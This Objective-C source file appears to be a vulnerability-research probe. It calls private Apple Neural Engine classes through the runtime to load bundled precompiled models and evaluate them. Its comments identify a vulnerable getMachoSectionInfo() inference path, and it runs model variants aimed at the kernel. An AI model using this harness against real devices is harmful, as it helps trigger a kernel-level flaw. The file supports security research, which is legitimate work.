#import "Probes.h"
#import "ProbeLog.h"

#import <dlfcn.h>
#ifndef OBJC_OLD_DISPATCH_PROTOTYPES
#define OBJC_OLD_DISPATCH_PROTOTYPES 1
#endif
#import <objc/message.h>
#import <objc/runtime.h>

// Private AppleNeuralEngine + IOSurface probe.
//
// The precompiled .hwx is loaded through _ANEModel/_ANEClient, then evaluated
// with an _ANERequest built from IOSurfaces.  The vulnerable
// getMachoSectionInfo() path is in the inference/BAR setup, not in loadModel.

typedef void *IOSurfaceRef;
typedef IOSurfaceRef (*IOSurfaceCreateFn)(CFDictionaryRef);
static IOSurfaceCreateFn gIOSCreate = NULL;

static BOOL ANE_LoadIOSurface(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW);
        if (h) gIOSCreate = (IOSurfaceCreateFn)dlsym(h, "IOSurfaceCreate");
    });
    return gIOSCreate != NULL;
}

static IOSurfaceRef ANE_MakeSurface(size_t bytes) {
    if (!gIOSCreate) return NULL;
    NSDictionary *props = @{
        @"IOSurfaceWidth": @(bytes),
        @"IOSurfaceHeight": @1,
        @"IOSurfaceBytesPerElement": @1,
        @"IOSurfaceBytesPerRow": @(bytes),
        @"IOSurfaceAllocSize": @(bytes),
        @"IOSurfacePixelFormat": @0,
    };
    return gIOSCreate((__bridge CFDictionaryRef)props);
}

static NSString *ANE_PathForBase(NSString *base) {
    NSBundle *b = [NSBundle mainBundle];
    NSString *p = [b pathForResource:base ofType:nil inDirectory:@"ane_models"];
    if (!p) p = [b pathForResource:base ofType:nil];
    if (!p) {
        NSString *hwx = [b pathForResource:base ofType:@"hwx"];
        if (hwx) p = [hwx stringByDeletingLastPathComponent];
    }
    return p;
}

// Load the model and return the live client/model objects.
static BOOL ANE_OpenBase(NSString *base, NSString *tag, id *outClient, id *outModel) {
    ProbeLog *log = [ProbeLog shared];
    void *h = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW);
    if (!h) {
        [log log:@"ANE %@: dlopen failed: %s", base, dlerror() ?: "?"];
        return NO;
    }

    Class modelClass = NSClassFromString(@"_ANEModel");
    Class clientClass = NSClassFromString(@"_ANEClient");
    if (!modelClass || !clientClass) {
        [log log:@"ANE %@: classes missing", base];
        return NO;
    }

    NSString *path = ANE_PathForBase(base);
    if (!path) {
        [log log:@"ANE %@: model bundle not found", base];
        return NO;
    }
    NSURL *url = [NSURL fileURLWithPath:path isDirectory:YES];
    [log log:@"ANE %@: model dir=%@", base, path];

    SEL modelSel = sel_registerName("modelAtURL:key:");
    id model = ((id (*)(id, SEL, id, id))objc_msgSend)(modelClass, modelSel, url, tag);
    if (!model) {
        [log log:@"ANE %@: modelAtURL returned nil", base];
        return NO;
    }

    // -[_ANEClient init] is a stub that always returns nil in this build.
    SEL initSel = sel_registerName("initWithRestrictedAccessAllowed:");
    id client = nil;
    if ([clientClass instancesRespondToSelector:initSel]) {
        id alloc = ((id (*)(id, SEL))objc_msgSend)(clientClass, sel_registerName("alloc"));
        client = ((id (*)(id, SEL, BOOL))objc_msgSend)(alloc, initSel, NO);
        [log log:@"ANE %@: initWithRestrictedAccessAllowed:NO -> %p", base, (__bridge void *)client];
        if (!client) {
            alloc = ((id (*)(id, SEL))objc_msgSend)(clientClass, sel_registerName("alloc"));
            client = ((id (*)(id, SEL, BOOL))objc_msgSend)(alloc, initSel, YES);
            [log log:@"ANE %@: initWithRestrictedAccessAllowed:YES -> %p", base, (__bridge void *)client];
        }
    }
    if (!client) {
        [log log:@"ANE %@: _ANEClient initialization returned nil", base];
        return NO;
    }

    SEL loadSel = sel_registerName("loadModel:options:qos:error:");
    Method m = class_getInstanceMethod(clientClass, loadSel);
    if (!m) {
        [log log:@"ANE %@: _ANEClient lacks loadModel:options:qos:error:", base];
        return NO;
    }
    const char *enc = method_getTypeEncoding(m);
    [log log:@"ANE %@: loadModel encoding=%s", base, enc ?: "?"];

    NSDictionary *opts = @{ @"kANEFModelPreCompiledValue": @YES };
    NSError *err = nil;
    BOOL ok = NO;
    if (enc && enc[0] == 'B') {
        ok = ((BOOL (*)(id, SEL, id, id, unsigned int, NSError **))objc_msgSend)(
            client, loadSel, model, opts, 0x19, &err);
    } else if (enc && enc[0] == 'v') {
        ((void (*)(id, SEL, id, id, unsigned int, NSError **))objc_msgSend)(
            client, loadSel, model, opts, 0x19, &err);
        ok = (err == nil);
    } else {
        [log log:@"ANE %@: unsupported loadModel return encoding", base];
        return NO;
    }
    [log log:@"ANE %@: loadModel ok=%d err=%@", base, ok, err.localizedDescription ?: @"nil"];
    if (!ok) return NO;

    *outClient = client;
    *outModel = model;
    return YES;
}

// The model's input is t_0 (k=6, w=48, h=48); output is output_uv
// (k=1, w=192, h=192).  Try fp16 first, then fp32.
static BOOL ANE_TryEval(id client, id model, NSUInteger elemBytes, NSString *tag) {
    ProbeLog *log = [ProbeLog shared];
    Class reqClass = NSClassFromString(@"_ANERequest");
    Class ioClass = NSClassFromString(@"_ANEIOSurfaceObject");
    if (!reqClass || !ioClass) {
        [log log:@"ANE %@: _ANERequest/_ANEIOSurfaceObject missing", tag];
        return NO;
    }

    // numInputs/numOutputs are totals across the model's configurations.
    // procedure 0 is the default configuration; ask it for its own symbols.
    SEL pcSel = sel_registerName("proceduresCount");
    NSUInteger pc = 0;
    if ([model respondsToSelector:pcSel])
        pc = ((NSUInteger (*)(id, SEL))objc_msgSend)(model, pcSel);

    NSArray *inIndices = nil;
    NSArray *outIndices = nil;
    SEL iiSel = sel_registerName("inputSymbolIndicesForProcedureIndex:");
    SEL oiSel = sel_registerName("outputSymbolIndicesForProcedureIndex:");
    if ([model respondsToSelector:iiSel])
        inIndices = ((id (*)(id, SEL, id))objc_msgSend)(model, iiSel, @0);
    if ([model respondsToSelector:oiSel])
        outIndices = ((id (*)(id, SEL, id))objc_msgSend)(model, oiSel, @0);
    if (![inIndices isKindOfClass:[NSArray class]]) inIndices = @[ @0 ];
    if (![outIndices isKindOfClass:[NSArray class]]) outIndices = @[ @0, @1 ];

    NSUInteger nIn = inIndices.count ?: 1;
    NSUInteger nOut = outIndices.count ?: 2;
    [log log:@"ANE %@: procedures=%lu inIdx=%@ outIdx=%@",
        tag, (unsigned long)pc, inIndices, outIndices];

    // .hwx symbol table, default configuration:
    //   __0@default__t_0             n-stride 36864
    //   __0@default_0_output_uv/y    n-stride 73728
    size_t inBytes = 36864;
    size_t outBytes = 73728;

    NSMutableArray *inWraps = [NSMutableArray array];
    NSMutableArray *outWraps = [NSMutableArray array];
    NSMutableArray<NSValue *> *surfaces = [NSMutableArray array];

    for (NSUInteger i = 0; i < nIn; i++) {
        IOSurfaceRef s = ANE_MakeSurface(inBytes);
        if (!s) {
            [log log:@"ANE %@: input IOSurfaceCreate failed", tag];
            goto fail;
        }
        [surfaces addObject:[NSValue valueWithPointer:s]];
        id w = ((id (*)(id, SEL, void *))objc_msgSend)(
            ioClass, sel_registerName("objectWithIOSurface:"), s);
        if (!w) {
            [log log:@"ANE %@: input _ANEIOSurfaceObject wrap failed", tag];
            goto fail;
        }
        [inWraps addObject:w];
    }

    for (NSUInteger i = 0; i < nOut; i++) {
        IOSurfaceRef s = ANE_MakeSurface(outBytes);
        if (!s) {
            [log log:@"ANE %@: output IOSurfaceCreate failed", tag];
            goto fail;
        }
        [surfaces addObject:[NSValue valueWithPointer:s]];
        id w = ((id (*)(id, SEL, void *))objc_msgSend)(
            ioClass, sel_registerName("objectWithIOSurface:"), s);
        if (!w) {
            [log log:@"ANE %@: output _ANEIOSurfaceObject wrap failed", tag];
            goto fail;
        }
        [outWraps addObject:w];
    }

    {
        SEL reqSel = sel_registerName(
            "requestWithInputs:inputIndices:outputs:outputIndices:weightsBuffer:perfStats:procedureIndex:");
        id req = ((id (*)(id, SEL, id, id, id, id, id, id, id))objc_msgSend)(
            reqClass, reqSel,
            inWraps, inIndices, outWraps, outIndices, nil, nil, @0);
        if (!req) {
            [log log:@"ANE %@: _ANERequest creation failed", tag];
            goto fail;
        }

        SEL evalSel = sel_registerName("evaluateWithModel:options:request:qos:error:");
        Method m = class_getInstanceMethod([client class], evalSel);
        if (!m) {
            [log log:@"ANE %@: _ANEClient lacks evaluateWithModel", tag];
            goto fail;
        }
        const char *enc = method_getTypeEncoding(m);
        [log log:@"ANE %@: evaluate encoding=%s in=%zu out=%zu",
            tag, enc ?: "?", inBytes, outBytes];

        NSError *err = nil;
        BOOL ok = NO;
        if (enc && enc[0] == 'B') {
            ok = ((BOOL (*)(id, SEL, id, id, id, unsigned int, NSError **))objc_msgSend)(
                client, evalSel, model, @{}, req, 0x19, &err);
        } else if (enc && enc[0] == 'v') {
            ((void (*)(id, SEL, id, id, id, unsigned int, NSError **))objc_msgSend)(
                client, evalSel, model, @{}, req, 0x19, &err);
            ok = (err == nil);
        } else {
            [log log:@"ANE %@: unsupported evaluate return encoding", tag];
            goto fail;
        }

        [log log:@"ANE %@: evaluate ok=%d err=%@", tag, ok, err.localizedDescription ?: @"nil"];
        for (NSValue *v in surfaces) CFRelease((CFTypeRef)[v pointerValue]);
        return ok;
    }

fail:
    for (NSValue *v in surfaces) CFRelease((CFTypeRef)[v pointerValue]);
    return NO;
}

static BOOL ANE_EvalBase(NSString *base, NSString *tag) {
    id client = nil;
    id model = nil;
    if (!ANE_OpenBase(base, tag, &client, &model)) return NO;
    if (!ANE_LoadIOSurface()) {
        [[ProbeLog shared] log:@"ANE %@: IOSurface unavailable", tag];
        return NO;
    }
    return ANE_TryEval(client, model, 2, tag);
}

static BOOL ANE_EvalGate(NSString *base, NSString *tag) {
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    if (![d boolForKey:@"aneLoadOK"]) {
        [[ProbeLog shared] log:@"ANE %@: skipped (ane_original evaluate failed)", base];
        return NO;
    }
    return ANE_EvalBase(base, tag);
}

void ProbeANE_Load(void) {
    BOOL ok = ANE_EvalBase(@"ane_original", @"ane_original");
    [[NSUserDefaults standardUserDefaults] setBool:ok forKey:@"aneLoadOK"];
    [[NSUserDefaults standardUserDefaults] synchronize];
    [[ProbeLog shared] log:@"ANE original gate=%d", ok];
}

void ProbeANE_TextKernel(void)   { ANE_EvalGate(@"ane_text_kernel", @"ane_text_kernel"); }
void ProbeANE_TextANE(void)      { ANE_EvalGate(@"ane_text_ane", @"ane_text_ane"); }
void ProbeANE_FVMLibKernel(void) { ANE_EvalGate(@"ane_fvmlib_kernel", @"ane_fvmlib_kernel"); }
void ProbeANE_AllKernel(void)    { ANE_EvalGate(@"ane_all_kernel", @"ane_all_kernel"); }
